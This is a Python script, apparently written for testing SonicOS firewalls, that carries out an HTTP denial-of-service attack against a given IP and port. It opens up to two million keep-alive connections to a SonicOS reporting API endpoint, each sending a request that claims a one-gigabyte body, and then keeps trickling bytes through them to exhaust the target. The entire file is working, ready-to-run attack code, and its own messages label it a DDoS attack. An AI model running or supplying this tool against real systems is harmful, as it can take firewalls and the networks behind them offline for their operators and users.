#coding:utf-8
"""
Author:Hou Yuling
Time:6/27/2022 4:24 PM
Updated: 2026-04-15 - Skip login due to Python 3.5 compatibility
"""

import socket
import time
import sys
import signal
from threading import *
import requests
from requests.auth import HTTPDigestAuth
import json
import urllib3
import argparse
import logging
from datetime import datetime

urllib3.disable_warnings()

# Setup logging
log_file = "/tmp/ddos_http_{}.log".format(datetime.now().strftime('%Y%m%d_%H%M%S'))
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(message)s',
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)

parser = argparse.ArgumentParser(description="python DDOS.py --ip x.x.x.x --port xx --username xx --password xx --duration xx")
parser.add_argument('--ip', type=str, required=True, help='specify target ip')
parser.add_argument('--port', type=int, required=True, help='specify target port')
parser.add_argument('--username', type=str, required=True, help='specify username')
parser.add_argument('--password', type=str, required=True, help='specify password')
parser.add_argument('--duration', type=int, default=60, help='attack duration in seconds (default: 60)')
args = parser.parse_args()

MAX_CONN = 2000000
connection_lock = BoundedSemaphore(value=MAX_CONN)
PORT = args.port
HOST = args.ip
DURATION = args.duration
PAGE = "/api/sonicos/reporting/status/system"

buf = ("GET %s HTTP/1.1\r\n"
       "Host: %s\r\n"
       "Referer: https://%s/\r\n"
       "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.67 Safari/537.36\r\n"
       "Content-Length: 1000000000\r\n"
       "Connection:keep-alive"
       "\r\n" % (PAGE, HOST, HOST))

socks = []
attack_running = True

def signal_handler(sig, frame):
    """Handle Ctrl+C and timeout signals"""
    global attack_running
    logging.info("Received stop signal, shutting down...")
    attack_running = False

def conn_thread():
    """Create connections and send initial HTTP requests"""
    global socks
    conn_count = 0
    logging.info("[*] Connection thread started")
    
    while attack_running and conn_count < MAX_CONN:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((HOST, PORT))
            s.send(bytes(buf, encoding='utf-8'))
            socks.append(s)
            conn_count += 1
            
            if conn_count % 100 == 0:
                logging.info("[+] Connections established: %d" % conn_count)
                
        except Exception as ex:
            logging.debug("[-] Connection error: %s" % ex)
            time.sleep(0.5)
    
    logging.info("[*] Connection thread finished. Total connections: %d" % conn_count)

def send_thread():
    """Keep sending data through established connections"""
    global socks
    loop_count = 0
    logging.info("[*] Send thread started")
    
    while attack_running and loop_count < 100:
        for s in socks[:]:
            if not attack_running:
                break
            try:
                s.send(bytes("ddos", encoding='utf-8'))
            except Exception as ex:
                logging.debug("[-] Send error: %s" % ex)
                if s in socks:
                    socks.remove(s)
                try:
                    s.close()
                except:
                    pass
        
        loop_count += 1
        if loop_count % 10 == 0:
            logging.info("[*] Send loop %d completed, active connections: %d" % (loop_count, len(socks)))
        
        time.sleep(1)
    
    logging.info("[*] Send thread finished")

def cleanup():
    """Close all sockets"""
    global socks
    logging.info("[*] Cleaning up %d connections..." % len(socks))
    for s in socks:
        try:
            s.close()
        except:
            pass
    socks = []

if __name__ == "__main__":
    # Register signal handler
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    logging.info("=" * 50)
    logging.info("🔥 HTTP DDoS Attack Started")
    logging.info("Target: %s:%d" % (HOST, PORT))
    logging.info("Duration: %d seconds" % DURATION)
    logging.info("=" * 50)
    
    # Skip login due to Python 3.5 compatibility issue
    logging.info("[*] Skipping firewall login (Python 3.5 compatibility)")
    logging.info("[*] Starting attack directly...")
    
    # Start attack threads
    conn_th = Thread(target=conn_thread, args=())
    send_th = Thread(target=send_thread, args=())
    
    conn_th.start()
    send_th.start()
    
    # Run for specified duration
    logging.info("[*] Attack running for %d seconds..." % DURATION)
    time.sleep(DURATION)
    
    # Stop attack
    attack_running = False
    logging.info("[*] Stopping attack...")
    
    # Wait for threads to finish
    conn_th.join(timeout=5)
    send_th.join(timeout=5)
    
    # Cleanup
    cleanup()
    
    logging.info("=" * 50)
    logging.info("✅ HTTP DDoS Attack Completed")
    logging.info("Log saved to: %s" % log_file)
    logging.info("=" * 50)
    
    sys.exit(0)